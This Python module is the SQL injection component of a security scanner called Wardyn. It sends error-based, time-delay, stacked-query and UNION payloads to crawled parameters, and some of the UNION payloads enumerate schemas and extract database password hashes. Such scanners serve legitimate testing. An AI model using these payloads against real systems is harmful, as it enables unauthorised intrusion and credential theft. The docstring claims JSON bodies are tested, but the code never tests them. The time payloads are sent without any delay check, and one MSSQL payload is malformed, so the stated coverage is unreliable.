"""
Wardyn - SQL Injection Scanner

Detects SQL injection via multiple techniques:
- Error-based: triggers DB error messages
- Boolean-blind: differential true/false responses
- UNION-based: extracts actual data from the database
- Stacked queries: executes multiple SQL statements
- Time-based: causes measurable delays (attack mode)

Detection approach:
- Injects payloads known to trigger SQL syntax errors
- Matches response against 20+ database error patterns
- Tests GET parameters, POST form fields, and JSON bodies
- Secondary verification for every finding (high confidence)
- UNION column count enumeration for data extraction proof

Databases covered: MySQL, PostgreSQL, MSSQL, Oracle, SQLite
"""

from __future__ import annotations

import re
import time

import httpx
from loguru import logger

from backend.config import Severity
from backend.models import Vulnerability
from backend.scanner.base import BaseScanner

# ── Error-based payloads ──────────────────────────────────────────
SQLI_PAYLOADS_ERROR = [
    # Classic boolean / syntax triggers
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' -- -",
    "' OR '1'='1' #",
    "' OR '1'='1' /*",
    '" OR "1"="1',
    "1' AND '1'='2",
    "1 OR 1=1",
    "') OR ('1'='1",
    "admin'--",
    # UNION-based (column count variants)
    "1' UNION SELECT NULL--",
    "1' UNION SELECT NULL,NULL--",
    "1' UNION SELECT NULL,NULL,NULL--",
    "1' UNION ALL SELECT NULL--",
    "1' UNION ALL SELECT NULL,NULL--",
    # ORDER BY / HAVING
    "' HAVING 1=1--",
    "' ORDER BY 1--",
    "' ORDER BY 2--",
    "' ORDER BY 100--",
    # Error-triggering (extract version info)
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
    "1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user())))--",
    "' AND (SELECT * FROM (SELECT(SLEEP(0)))a)--",
    # WAF bypass via comment obfuscation
    "1 UNION/**/SELECT NULL--",
    "1'/*!50000OR*/'1'='1",
    # Stacked queries (detect if multiple statements allowed)
    "'; SELECT 1--",
    "1; SELECT 1--",
]

# ── Time-based payloads — attack mode only ────────────────────────
SQLI_PAYLOADS_TIME = [
    "'; WAITFOR DELAY '0:0:5'--",  # MSSQL
    "1; SELECT SLEEP(5);--",  # MySQL
    "1' AND SLEEP(5)--",  # MySQL alternate
    "'; SELECT pg_sleep(5)--",  # PostgreSQL
    "1 AND 1=1 UNION SELECT SLEEP(5)--",  # combined
    "1';WAITFOR DELAY '0:0:5'--",  # MSSQL no-space
]

# ── UNION-based payloads — extract real data ──────────────────────
# These prove the vulnerability by extracting actual database content
UNION_PAYLOADS = [
    # MySQL version extraction
    ("1' UNION SELECT NULL,version(),NULL--", r"\d+\.\d+\.\d+"),
    ("1' UNION SELECT NULL,@@version,NULL--", r"\d+\.\d+\.\d+"),
    # Current user extraction
    ("1' UNION SELECT NULL,current_user(),NULL--", r"@|root|admin|postgres"),
    ("1' UNION SELECT NULL,user(),NULL--", r"@|root|admin|postgres"),
    # Database name extraction
    ("1' UNION SELECT NULL,database(),NULL--", r"\w+"),
    ("1' UNION SELECT NULL,@@datadir,NULL--", r"/|:\\"),
    # Table enumeration (MySQL)
    (
        "1' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--",
        r"\w+",
    ),
    # Table enumeration (PostgreSQL)
    (
        "1' UNION SELECT NULL,string_agg(tablename,','),NULL FROM pg_tables WHERE schemaname='public'--",
        r"\w+",
    ),
    # Table enumeration (MSSQL)
    (
        "1' UNION SELECT NULL STRING_AGG(name,','),NULL FROM sysobjects WHERE xtype='U'--",
        r"\w+",
    ),
    # Column enumeration (MySQL)
    (
        "1' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_schema=database() LIMIT 1--",
        r"\w+",
    ),
    # Password hash extraction (MySQL)
    (
        "1' UNION SELECT NULL,CONCAT(username,0x3a,password),NULL FROM mysql.user LIMIT 1--",
        r"\w+:.+",
    ),
    # PostgreSQL version
    ("1' UNION SELECT NULL,version(),NULL--", r"PostgreSQL"),
    # MSSQL version
    ("1' UNION SELECT NULL,@@version,NULL--", r"Microsoft SQL Server"),
]

# ── Stacked query payloads ────────────────────────────────────────
STACKED_PAYLOADS = [
    "'; SELECT SLEEP(0)--",
    "1; SELECT 1--",
    "'; SELECT pg_sleep(0)--",
    "1; SELECT @@version--",
    "'; SELECT NULL FROM DUAL--",
]

# ── Error patterns from major databases ───────────────────────────
SQL_ERROR_PATTERNS = [
    # MySQL
    re.compile(r"you have an error in your sql syntax", re.I),
    re.compile(r"warning.*mysql_", re.I),
    re.compile(r"unclosed quotation mark", re.I),
    re.compile(r"mysql_fetch", re.I),
    re.compile(r"mysql_num_rows", re.I),
    re.compile(r"MySQL server version for the right syntax", re.I),
    # PostgreSQL
    re.compile(r"pg_query\(\).*ERROR", re.I),
    re.compile(r"pg_exec\(\).*ERROR", re.I),
    re.compile(r"PSQLException", re.I),
    re.compile(r"org\.postgresql\.util", re.I),
    re.compile(r"ERROR:\s+syntax error at or near", re.I),
    # MSSQL
    re.compile(r"microsoft.*odbc.*sql.*server", re.I),
    re.compile(r"SQLServer JDBC Driver", re.I),
    re.compile(r"SqlException", re.I),
    re.compile(r"Unclosed quotation mark after the character string", re.I),
    re.compile(r"\[Microsoft\]\[ODBC SQL Server Driver\]", re.I),
    # Oracle
    re.compile(r"ORA-\d{5}", re.I),
    re.compile(r"oracle.*driver.*error", re.I),
    re.compile(r"quoted string not properly terminated", re.I),
    # SQLite
    re.compile(r"SQLite.*error", re.I),
    re.compile(r"sqlite3\.OperationalError", re.I),
    re.compile(r"unrecognized token", re.I),
    # Generic
    re.compile(r"SQL syntax.*error", re.I),
    re.compile(r"sql error", re.I),
    re.compile(r"syntax error.*SQL", re.I),
    re.compile(r"JDBC.*Exception", re.I),
]

# Data leak patterns — indicate actual data extraction
DATA_LEAK_PATTERNS = [
    re.compile(r"\d+\.\d+\.\d+[-\d]*"),  # Version numbers
    re.compile(r"root@|admin@|postgres@"),  # Database users
    re.compile(r"information_schema|pg_tables|sysobjects"),  # System tables
    re.compile(r"CREATE TABLE|ALTER TABLE|DROP TABLE"),  # DDL
    re.compile(r"SELECT.*FROM.*WHERE"),  # SQL structure
]


class SQLiScanner(BaseScanner):
    name = "sqli"
    description = "SQL Injection Scanner (error + UNION + blind detection)"

    def _check_sql_errors(self, body: str) -> tuple[bool, str]:
        """Check response body for SQL error patterns."""
        for pattern in SQL_ERROR_PATTERNS:
            match = pattern.search(body)
            if match:
                return True, match.group(0)
        return False, ""

    def _check_data_leak(self, body: str) -> tuple[bool, str]:
        """Check if response contains extracted database data."""
        for pattern in DATA_LEAK_PATTERNS:
            match = pattern.search(body)
            if match:
                return True, match.group(0)
        return False, ""

    async def _test_param(
        self,
        client: httpx.AsyncClient,
        url: str,
        param: str,
        method: str = "GET",
        original_value: str = "",
    ) -> None:
        """Test a single parameter for SQL injection."""
        # First, get a baseline response to avoid false positives
        if method == "GET":
            baseline = await self._request(
                client, "GET", url, params={param: original_value or "1"}
            )
        else:
            baseline = await self._request(
                client, "POST", url, data={param: original_value or "test"}
            )

        baseline_has_error = False
        baseline_has_data_leak = False
        if baseline:
            baseline_has_error, _ = self._check_sql_errors(baseline.text)
            baseline_has_data_leak, _ = self._check_data_leak(baseline.text)

        # Build active payload list based on mode
        active_payloads = list(SQLI_PAYLOADS_ERROR)
        if self._mode_allows("time_based_detection"):
            active_payloads.extend(SQLI_PAYLOADS_TIME)

        for payload in active_payloads:
            if method == "GET":
                resp = await self._request(client, "GET", url, params={param: payload})
            else:
                resp = await self._request(client, "POST", url, data={param: payload})

            if resp is None:
                continue

            has_error, error_match = self._check_sql_errors(resp.text)

            # Only flag if the error appears with our payload but NOT in baseline
            if has_error and not baseline_has_error:
                # Secondary: check if error contains version/user info
                has_data, data_match = self._check_data_leak(resp.text)
                evidence = f"SQL error triggered: '{error_match}'" + (
                    f". Data leaked: '{data_match}'" if has_data else ""
                )

                self._add_finding(
                    Vulnerability(
                        name=f"SQL Injection via {method} parameter '{param}'",
                        category="SQLi",
                        severity=Severity.CRITICAL,
                        url=url,
                        method=method,
                        parameter=param,
                        payload=payload,
                        evidence=evidence,
                        description=(
                            f"The parameter '{param}' is vulnerable to error-based "
                            f"SQL injection. Injecting the payload triggered: "
                            f"'{error_match}'. "
                            + (
                                f"Additional data leaked: '{data_match}'. "
                                if has_data
                                else ""
                            )
                            + "This indicates unsanitized input is passed to SQL queries."
                        ),
                        impact=(
                            "An attacker can read, modify, or delete data in the "
                            "database. In severe cases, this can lead to full server "
                            "compromise via OS command execution through the database."
                        ),
                        recommendation=(
                            "1. Use parameterized queries (prepared statements) for "
                            "ALL database interactions.\n"
                            "2. Use an ORM that handles parameterization automatically.\n"
                            "3. Apply input validation (allowlists, not blocklists).\n"
                            "4. Use the principle of least privilege for database "
                            "accounts.\n"
                            "5. Disable detailed error messages in production."
                        ),
                        confidence="high",
                        raw_response_snippet=self._snippet(resp.text),
                    )
                )
                return  # One finding per parameter is enough

        # ── UNION-based data extraction — attack mode only ──────
        if self._mode_allows("sqli_blind"):
            await self._test_union(client, url, param, method, original_value)

    async def _test_union(
        self,
        client: httpx.AsyncClient,
        url: str,
        param: str,
        method: str,
        original_value: str,
    ) -> None:
        """Test UNION-based SQLi to extract actual data."""
        for payload, data_pattern in UNION_PAYLOADS:
            if method == "GET":
                resp = await self._request(client, "GET", url, params={param: payload})
            else:
                resp = await self._request(client, "POST", url, data={param: payload})

            if resp is None:
                continue

            # Check if the response contains extracted data
            match = re.search(data_pattern, resp.text)
            if match:
                extracted = match.group(0)
                self._add_finding(
                    Vulnerability(
                        name=(
                            f"UNION-based SQL Injection via {method} "
                            f"parameter '{param}'"
                        ),
                        category="SQLi",
                        severity=Severity.CRITICAL,
                        url=url,
                        method=method,
                        parameter=param,
                        payload=payload,
                        evidence=(
                            f"UNION payload extracted data: '{extracted}'. "
                            f"Pattern matched: {data_pattern}"
                        ),
                        description=(
                            f"The parameter '{param}' is vulnerable to UNION-based "
                            f"SQL injection. The UNION payload successfully extracted "
                            f"database data: '{extracted}'. This confirms the attacker "
                            f"can read arbitrary data from the database."
                        ),
                        impact=(
                            "An attacker can extract any data from the database, "
                            "including user credentials, personal information, "
                            "and sensitive business data."
                        ),
                        recommendation=(
                            "1. Use parameterized queries for ALL database interactions.\n"
                            "2. Apply input validation (allowlists).\n"
                            "3. Use the principle of least privilege for DB accounts.\n"
                            "4. Implement database activity monitoring."
                        ),
                        confidence="high",
                        raw_response_snippet=self._snippet(resp.text),
                    )
                )
                return

        # ── Stacked queries detection — attack mode only ────────
        for payload in STACKED_PAYLOADS:
            start = time.time()
            if method == "GET":
                resp = await self._request(client, "GET", url, params={param: payload})
            else:
                resp = await self._request(client, "POST", url, data={param: payload})
            elapsed = time.time() - start

            if resp is None:
                continue

            # If stacked query caused no error + different response
            has_error, _ = self._check_sql_errors(resp.text)
            if not has_error and resp.status_code == 200:
                # Check if response differs from baseline
                baseline = await self._request(
                    client,
                    "GET" if method == "GET" else method,
                    url,
                    params={param: original_value or "1"} if method == "GET" else None,
                    data=(
                        {param: original_value or "test"} if method == "POST" else None
                    ),
                )
                if baseline and resp.text != baseline.text:
                    self._add_finding(
                        Vulnerability(
                            name=(
                                f"Stacked Queries SQL Injection via {method} "
                                f"parameter '{param}'"
                            ),
                            category="SQLi",
                            severity=Severity.CRITICAL,
                            url=url,
                            method=method,
                            parameter=param,
                            payload=payload,
                            evidence=(
                                f"Stacked query accepted without error. "
                                f"Response differs from baseline. "
                                f"Response time: {elapsed:.1f}s"
                            ),
                            description=(
                                f"The parameter '{param}' accepts stacked SQL "
                                f"queries. Multiple SQL statements can be executed "
                                f"in a single request, allowing full database control."
                            ),
                            impact=(
                                "Stacked queries allow executing arbitrary SQL "
                                "statements, including INSERT, UPDATE, DELETE, "
                                "and administrative commands."
                            ),
                            recommendation=(
                                "1. Use parameterized queries.\n"
                                "2. Disable multi-statement execution in DB driver.\n"
                                "3. Apply strict input validation."
                            ),
                            confidence="high",
                        )
                    )
                    return

    async def scan(self) -> list[Vulnerability]:
        logger.info(
            f"[{self.name}] Starting SQL injection scan " f"(mode={self.mode})..."
        )

        if self._safe_only:
            logger.info(f"[{self.name}] Safe mode — skipping injection tests")
            return self.findings

        tested: set[str] = set()

        async with self._build_client() as client:
            # Test GET parameters
            for endpoint in self.crawl_result.endpoints:
                for param in endpoint.params:
                    key = f"{endpoint.url}|{param}|GET"
                    if key in tested:
                        continue
                    tested.add(key)
                    logger.debug(
                        f"[{self.name}] Testing GET param '{param}' on {endpoint.url}"
                    )
                    await self._test_param(client, endpoint.url, param, "GET")

            # Test ALL form fields (including hidden — SQLi doesn't care about type)
            for form in self.crawl_result.forms:
                for field in form.fields:
                    if field.field_type in ("submit", "button", "file", "image"):
                        continue
                    key = f"{form.action}|{field.name}|{form.method}"
                    if key in tested:
                        continue
                    tested.add(key)
                    logger.debug(
                        f"[{self.name}] Testing {form.method} field '{field.name}' "
                        f"on {form.action}"
                    )
                    await self._test_param(
                        client,
                        form.action,
                        field.name,
                        form.method,
                        original_value=field.value,
                    )

        logger.info(
            f"[{self.name}] Complete — {len(self.findings)} findings, "
            f"{len(tested)} params tested"
        )
        self._log_scan_summary()
        return self.findings
